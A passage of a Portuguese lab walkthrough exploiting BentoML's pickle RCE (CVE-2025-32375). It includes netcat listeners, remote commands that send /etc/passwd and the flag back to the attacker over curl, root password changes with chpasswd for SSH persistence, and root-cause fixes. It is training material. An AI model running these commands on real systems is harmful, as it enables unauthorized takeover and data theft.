| `else "id"` | Valor padrão caso não haja argumento — roda `id` como teste |

### Verificar identidade no alvo

**Passo 1:** iniciar listener (em segundo plano):

```bash
nc -lnvp 8000 > /tmp/exfil.txt 2>&1 &
```

**Passo 2:** executar exploit com comandos de reconhecimento:

```bash
python3 /tmp/exfil_cmd.py "id && whoami && hostname && cat /etc/passwd | grep -v nologin | grep -v false"
```

> ⚠️ **Payload executado no alvo — não executar isoladamente no atacante.** O argumento entre aspas (`"id && whoami..."`) é o comando que será executado em `192.168.200.234`, não localmente.

| Operador | O que faz | Por que aqui |
|---|---|---|
| `&&` | Executa o próximo comando só se o anterior retornou sucesso (exit code 0) | Encadeia comandos de forma condicional — se `id` falhar, para ali |
| `grep -v nologin` | `-v` inverte o grep: mostra linhas que NÃO contêm "nologin" | Filtra contas de serviço que não têm shell real |
| `grep -v false` | Remove contas com shell `/bin/false` | Deixa apenas usuários com shell real |

**Passo 3:** esperar e ler:

```bash
sleep 2 && cat /tmp/exfil.txt
```

**Saída obtida:**
```
listening on [any] 8000 ...
connect to [192.168.45.240] from (UNKNOWN) [192.168.200.234] 59532
POST / HTTP/1.1
Host: 192.168.45.240:8000
User-Agent: curl/7.68.0
Accept: */*
Content-Length: 113
Content-Type: application/x-www-form-urlencoded

root:x:0:0:root:/root:/bin/bashsync:x:4:65534:sync:/bin:/bin/syncubuntu:x:1000:1001:Ubuntu:/home/ubuntu:/bin/bash
```

**Interpretação do callback bruto:**

O nc recebeu uma requisição HTTP POST — isso é o curl do alvo enviando a saída. Os cabeçalhos HTTP (`POST / HTTP/1.1`, `Content-Length`, etc.) são parte do protocolo. O dado real começa após a linha em branco:

```
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
ubuntu:x:1000:1001:Ubuntu:/home/ubuntu:/bin/bash
```

(A saída aparece concatenada sem quebras de linha — é como o nc recebe os dados brutos.)

**Confirmação crítica:** estamos rodando como **root** (`uid=0`). O processo BentoML roda com privilégios de root — isso significa que qualquer comando que executarmos tem acesso total ao sistema.

---

## 10. Fase 6 — Localizar e Ler a Flag

**Objetivo:** encontrar onde o arquivo de flag está no sistema e exfiltrar seu conteúdo.

**Por quê não adivinhar o caminho:** em labs diferentes a flag pode estar em `/root/proof.txt`, `/home/user/local.txt`, `/flag.txt`, etc. Sempre confirmar com `find` antes de tentar `cat`.

### Localizar a flag com find

> ⚠️ **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
# Matar o listener anterior e criar novo
kill $(lsof -ti:8000) 2>/dev/null
nc -lnvp 8000 > /tmp/exfil4.txt 2>&1 &

# Executar find no alvo via exploit
python3 /tmp/exfil_cmd.py "find /root /home -type f 2>/dev/null"
sleep 4 && cat /tmp/exfil4.txt
```

**Tabela de parâmetros do find:**

| Parâmetro | O que faz | Por que aqui |
|---|---|---|
| `find` | Ferramenta de busca de arquivos no filesystem | Varre recursivamente diretórios |
| `/root /home` | Diretórios onde começar a busca | Flags em labs ficam tipicamente no home de root ou dos usuários |
| `-type f` | Busca apenas arquivos regulares (exclui diretórios, links) | Evita listar estruturas de diretório desnecessárias |
| `2>/dev/null` | Descarta mensagens de erro (como "Permission denied") | Sem isso, erros de permissão inundam a saída; o `2>` redireciona stderr, `/dev/null` descarta |

**Saída obtida (trecho relevante da saída completa):**
```
...
/root/.bashrc
/root/.profile
/root/.ssh/authorized_keys
/root/proof.txt       ← AQUI ESTÁ A FLAG
/home/ubuntu/.bash_logout
/home/ubuntu/.profile
/home/ubuntu/.bashrc
/home/ubuntu/.ssh/authorized_keys
```

(Saída truncada — a real continha todo o cache de pip de `/root/.cache/pip/http/` também, com centenas de arquivos)

**Decisão:** encontramos `/root/proof.txt` — esse é o arquivo de flag.

### Ler a flag

> ⚠️ **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
kill $(lsof -ti:8000) 2>/dev/null
nc -lnvp 8000 > /tmp/flag.txt 2>&1 &
python3 /tmp/exfil_cmd.py "cat /root/proof.txt"
sleep 3 && cat /tmp/flag.txt
```

**Tabela de parâmetros do kill + lsof:**

| Parte | O que faz | Por que aqui |
|---|---|---|
| `lsof -ti:8000` | Lista o PID do processo usando a porta 8000 (`-t` = só PID, `-i:8000` = filtra pela porta) | Precisamos matar o nc anterior antes de iniciar um novo na mesma porta |
| `kill $(...)` | Mata o processo cujo PID foi retornado por `lsof` | `$(...)` é substituição de comando — executa o de dentro e usa o resultado como argumento |
| `2>/dev/null` | Descarta erro caso nenhum processo esteja na porta | Se não houver processo, `lsof` retorna nada e `kill` daria erro — descartamos silenciosamente |

**Saída obtida (callback bruto do nc):**
```
listening on [any] 8000 ...
connect to [192.168.45.240] from (UNKNOWN) [192.168.200.234] 51762
POST / HTTP/1.1
Host: 192.168.45.240:8000
User-Agent: curl/7.68.0
Accept: */*
Content-Length: 32
Content-Type: application/x-www-form-urlencoded

71e9913f4c9c20b55ab6b1b33bf39b57
```

**Flag:** `71e9913f4c9c20b55ab6b1b33bf39b57`

O callback é uma requisição HTTP POST — os cabeçalhos são do protocolo. O dado real é o conteúdo após a linha em branco: o hash MD5 que é a flag do laboratório.

---

## 11. Fase 7 — Persistência via SSH (Troca de Senha do Root)

**Objetivo:** transformar o acesso RCE (que exige enviar um exploit a cada comando) em um acesso SSH permanente e interativo. Isso é mais conveniente para pós-exploração real.

**Por que trocar a senha e não adicionar chave SSH:** trocar a senha é mais simples e direto neste contexto. Em operações reais, adicionar uma chave SSH pública em `/root/.ssh/authorized_keys` é preferível por não alterar dados de autenticação do usuário — mas como este é um lab isolado, trocar a senha é aceitável.

### Trocar a senha do root

> ⚠️ **Ação destrutiva:** trocar a senha do root modifica permanentemente o sistema. Em um pentest real, sempre documente e reverta alterações como esta. No lab, isso é esperado.

> ⚠️ **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
kill $(lsof -ti:8000) 2>/dev/null
nc -lnvp 8000 > /tmp/passwd_change.txt 2>&1 &
python3 /tmp/exfil_cmd.py "echo 'root:Pwned123!' | chpasswd && echo OK"
sleep 3 && cat /tmp/passwd_change.txt
```

**Saída obtida (callback do nc):**
```
listening on [any] 8000 ...
connect to [192.168.45.240] from (UNKNOWN) [192.168.200.234] 53628
POST / HTTP/1.1
...
OK
```

**O que o `echo 'root:Pwned123!' | chpasswd` faz:**

| Parte | O que faz | Interpretado por |
|---|---|---|
| `echo 'root:Pwned123!'` | Imprime a string `root:Pwned123!` no stdout | bash do alvo |
| `\|` | Passa essa string para o stdin do próximo comando | bash do alvo |
| `chpasswd` | Lê pares `usuario:senha` do stdin e atualiza as senhas no sistema | bash do alvo (como root) |
| `&&` | Só executa o `echo OK` se o `chpasswd` retornou sucesso | bash do alvo |
| `echo OK` | Confirma que o comando anterior funcionou | bash do alvo — a string "OK" aparece no callback |

**Por que `chpasswd` em vez de `passwd`:** o comando `passwd` é interativo — pede a senha digitada no terminal. O `chpasswd` lê a senha do stdin no formato `usuario:senha`, perfeito para automação.

### Conectar via SSH

**Objetivo:** confirmar o acesso SSH e ter um shell interativo de root.

#### 🖥️ Na interface (jeito simples)
Abra um terminal e execute:
```bash
ssh root@192.168.200.234
# Quando pedir senha, digitar: Pwned123!
```

#### 🤖 Como eu fiz (com sshpass para não precisar digitar a senha)

> ⚠️ **Aviso de segurança:** usar `sshpass -p 'senha'` expõe a senha no histórico do shell e na lista de processos (`ps aux`). Em operações reais, prefira chave SSH ou omita o `-p` e digite a senha manualmente.

```bash
sshpass -p 'Pwned123!' ssh -o StrictHostKeyChecking=no root@192.168.200.234 "id && hostname && cat /root/proof.txt"
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que aqui |
|---|---|---|
| `sshpass` | Ferramenta que passa senha para o SSH de forma não-interativa | Permite rodar SSH sem prompt de senha — útil em scripts/automação |
| `-p 'Pwned123!'` | A senha a passar para o SSH | A senha que acabamos de definir com `chpasswd` |
| `ssh` | Cliente SSH | Protocolo seguro de acesso remoto |
| `-o StrictHostKeyChecking=no` | Não pergunta para confirmar a chave do servidor | Evita o prompt "Are you sure you want to continue connecting?" na primeira conexão |
| `root@192.168.200.234` | Usuário `root` no IP do alvo | Conecta como root usando a senha que trocamos |
| `"id && hostname && cat /root/proof.txt"` | Comandos a executar imediatamente após conectar | Confirmação rápida de acesso e releitura da flag |

**Saída obtida:**
```
Warning: Permanently added '192.168.200.234' (ED25519) to the known_hosts.
uid=0(root) gid=0(root) groups=0(root)
bentoml
71e9913f4c9c20b55ab6b1b33bf39b57
```

**Confirmação final:**
- `uid=0(root)` — acesso root via SSH confirmado
- `bentoml` — hostname do alvo
- `71e9913f4c9c20b55ab6b1b33bf39b57` — flag relida com sucesso pelo SSH

**Para abrir uma sessão interativa completa (sem executar apenas um comando):**

```bash
sshpass -p 'Pwned123!' ssh -o StrictHostKeyChecking=no root@192.168.200.234
```

Isso abre um terminal root completo onde você pode digitar qualquer comando livremente.

---

## 12. Causa-Raiz e Correção

| Vulnerabilidade | Causa no código | Impacto | Correção |
|---|---|---|---|
| **CVE-2025-32375 — Pickle RCE pré-auth** | `pickle.loads()` chamado diretamente sobre dados de requisição HTTP sem qualquer validação ou sanitização | RCE como root, sem credenciais, sem autenticação | Atualizar BentoML para >= 1.4.8 (correção: rejeitar `Content-Type: pickled` em endpoints externos ou usar formato seguro como JSON/Protocol Buffers) |
| **Execution server exposto publicamente** | O runner/execution server foi projetado para comunicação interna mas estava vinculado a `0.0.0.0:3000` (todas as interfaces) | Qualquer pessoa na rede pode interagir diretamente com o execution server | Vincular o execution server apenas a `127.0.0.1` (localhost) ou usar firewall para bloquear acesso externo à porta 3000 |
| **BentoML rodando como root** | O processo do BentoML não usa usuário dedicado com privilégios mínimos | RCE resulta diretamente em root — sem necessidade de privesc | Rodar o BentoML como usuário de serviço dedicado sem privilégios de root (princípio do menor privilégio) |

**Referência da vulnerabilidade:**  
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2025-32375  
- PoC usado: https://github.com/theGEBIRGE/CVE-2025-32375

---

## 13. Cadeia de Exploração Resumida

```
nmap -p- (14s) → portas 22, 3000, 8888
    ↓
nmap -p22,3000,8888 -sC -sV → BentoML Prediction Service, Uvicorn, OpenSSH 8.2p1
    ↓
curl -sI :3000 → HTTP 405, allow: POST → endpoint sem autenticação
curl -sI :8888 → HTTP 200, BentoML Swagger UI
    ↓
GitHub search "CVE-2025-32375 bentoml" → PoC em theGEBIRGE/CVE-2025-32375
    ↓
Entender os cabeçalhos necessários:
  Content-Type: application/vnd.bentoml.pickled
  Payload-Container: NdarrayContainer
  args-number: 1
    ↓
Construir payload Python com __reduce__ → os.system(reverse_shell)
    ↓
pickle.dumps() → bytes enviados via POST para :3000
    ↓
pickle.loads() no alvo → os.system() chamado → execução como root
    ↓
Exfiltrar via curl do alvo → nc listener no atacante
    ↓
find /root /home → /root/proof.txt
cat /root/proof.txt → 71e9913f4c9c20b55ab6b1b33bf39b57
    ↓
echo 'root:Pwned123!' | chpasswd → senha do root alterada
    ↓
ssh root@192.168.200.234 → acesso root interativo confirmado
```

---

## 14. Checklist — O que Sempre Observar em Alvos com Frameworks ML

- [ ] Frameworks ML (BentoML, MLflow, Ray Serve, TorchServe, Triton) frequentemente têm dois servidores: um externo (API pública) e um interno (execution/runner) — sempre checar se o interno está exposto
- [ ] Endpoints que aceitam apenas POST sem autenticação são candidatos a desserialização, SSRF ou command injection
- [ ] Cabeçalho `allow: POST` em uma resposta 405 revela que o endpoint existe mas exige o método correto
- [ ] Buscar CVEs no GitHub antes do Exploit-DB para vulnerabilidades de 2022 em diante
- [ ] Confirmar que o exploit realmente chega ao endpoint antes de insistir (curl para verificar se retorna 200/500 em vez de 404)
- [ ] Verificar sempre com qual usuário o serviço roda — `ps aux | grep bentoml` ou equivalente
- [ ] Em shells não-interativos, preferir exfiltração HTTP (curl para nc) a reverse shell quando não há terminal interativo disponível
- [ ] `find /root /home -type f 2>/dev/null` antes de qualquer `cat /root/proof.txt`
- [ ] Anotar o PID do listener antes de matar e recriar (`lsof -ti:PORTA`)

---

## 15. Glossário

| Termo | Definição |
|---|---|
| **RCE** | Remote Code Execution — execução remota de código. Categoria de vulnerabilidade onde o atacante consegue executar comandos arbitrários na máquina do alvo |
| **Desserialização** | Processo de converter bytes de volta em um objeto. O ponto perigoso: executar código durante esse processo |
| **Serialização** | Converter um objeto em bytes para armazenamento ou transmissão (o oposto de desserialização) |
| **Pickle** | Módulo Python para serialização de objetos. Perigoso porque executa código Python arbitrário durante a desserialização |
| **`__reduce__`** | Método especial do Python que define como um objeto é serializado/desserializado pelo pickle |
| **CVE** | Common Vulnerabilities and Exposures — sistema de identificação padronizado de vulnerabilidades. CVE-2025-32375 significa: vulnerabilidade registrada em 2025, número 32375 |
| **Uvicorn** | Servidor ASGI (Asynchronous Server Gateway Interface) em Python. O "motor" que serve aplicações FastAPI, BentoML e similares |
| **ASGI** | Asynchronous Server Gateway Interface — padrão para servidores web Python assíncronos (substitui o WSGI síncrono) |
| **BentoML** | Framework Python para servir modelos de Machine Learning como APIs |
| **Execution Server** | Componente interno do BentoML que processa o trabalho real dos modelos; projetado para comunicação interna, não externa |
| **Swagger UI** | Interface web que documenta e permite testar APIs REST. BentoML expõe automaticamente em `/` |
| **OpenAPI** | Especificação padrão para documentar APIs REST. O `/docs.json` é o arquivo OpenAPI do BentoML |
| **Prometheus** | Sistema de coleta de métricas. O BentoML expõe métricas no endpoint `/metrics` |
| **NSE** | Nmap Scripting Engine — sistema de scripts do nmap para coletar informações extras dos serviços |
| **Reverse shell** | Shell em que o alvo inicia a conexão TCP de volta para o atacante (ao contrário da conexão normal) |
| **Netcat (nc)** | Ferramenta de rede que lê/escreve dados em conexões TCP/UDP; usada aqui como listener |
| **Listener** | Processo que aguarda conexões entrantes numa porta específica |
| **Exfiltração** | Extração de dados do alvo para o atacante, geralmente através de um canal de comunicação |
| **`chpasswd`** | Comando Linux que atualiza senhas de usuários lendo pares `usuario:senha` do stdin |
| **sshpass** | Ferramenta que passa senhas para o SSH de forma não-interativa (evita o prompt) |
| **StrictHostKeyChecking** | Configuração do SSH que controla se ele verifica a chave do servidor contra `~/.ssh/known_hosts` |
| **Payload** | Os dados maliciosos enviados ao alvo para explorar a vulnerabilidade |
| **TTY / PTY** | Terminal / Pseudo-Terminal. Um shell sem PTY tem limitações (sem job control, sem clear, etc.) — o erro `cannot set terminal process group` indica isso |
| **`/dev/tcp`** | Arquivo especial do bash que abre uma conexão TCP quando lido/escrito |
| **`2>&1`** | Redirecionamento de stderr (file descriptor 2) para o mesmo lugar que stdout (file descriptor 1) |
| **`/dev/null`** | Arquivo especial que descarta tudo que é escrito nele; lido, retorna EOF imediatamente |
| **Princípio do menor privilégio** | Conceito de segurança: processos devem ter apenas as permissões mínimas necessárias para funcionar |
| **`lsof`** | List Open Files — lista arquivos/sockets abertos por processos; usado aqui para encontrar qual PID usa uma porta |
| **PoC** | Proof of Concept — código demonstrativo que prova que uma vulnerabilidade é explorável |
| **Privesc** | Privilege Escalation — escalada de privilégios; obter mais permissões do que as iniciais. Neste lab não foi necessária pois já entramos como root |
| **Callback** | Conexão de volta do alvo para o atacante; aqui, o curl do alvo enviando dados para nosso nc |
| **VPN / tun0** | Virtual Private Network / interface de rede virtual criada pela VPN. Em labs, o IP do atacante é o da `tun0`, não da placa de rede física |
| **f-string** | String com prefixo `f` em Python que permite interpolação de variáveis com `{variavel}` diretamente no texto |
| **`sys.argv`** | Lista em Python com os argumentos da linha de comando; `argv[0]` é o nome do script, `argv[1]` é o primeiro argumento |
| **stdin / stdout / stderr** | Fluxos padrão: entrada padrão (teclado), saída padrão (terminal), saída de erros (terminal). File descriptors 0, 1 e 2 respectivamente |
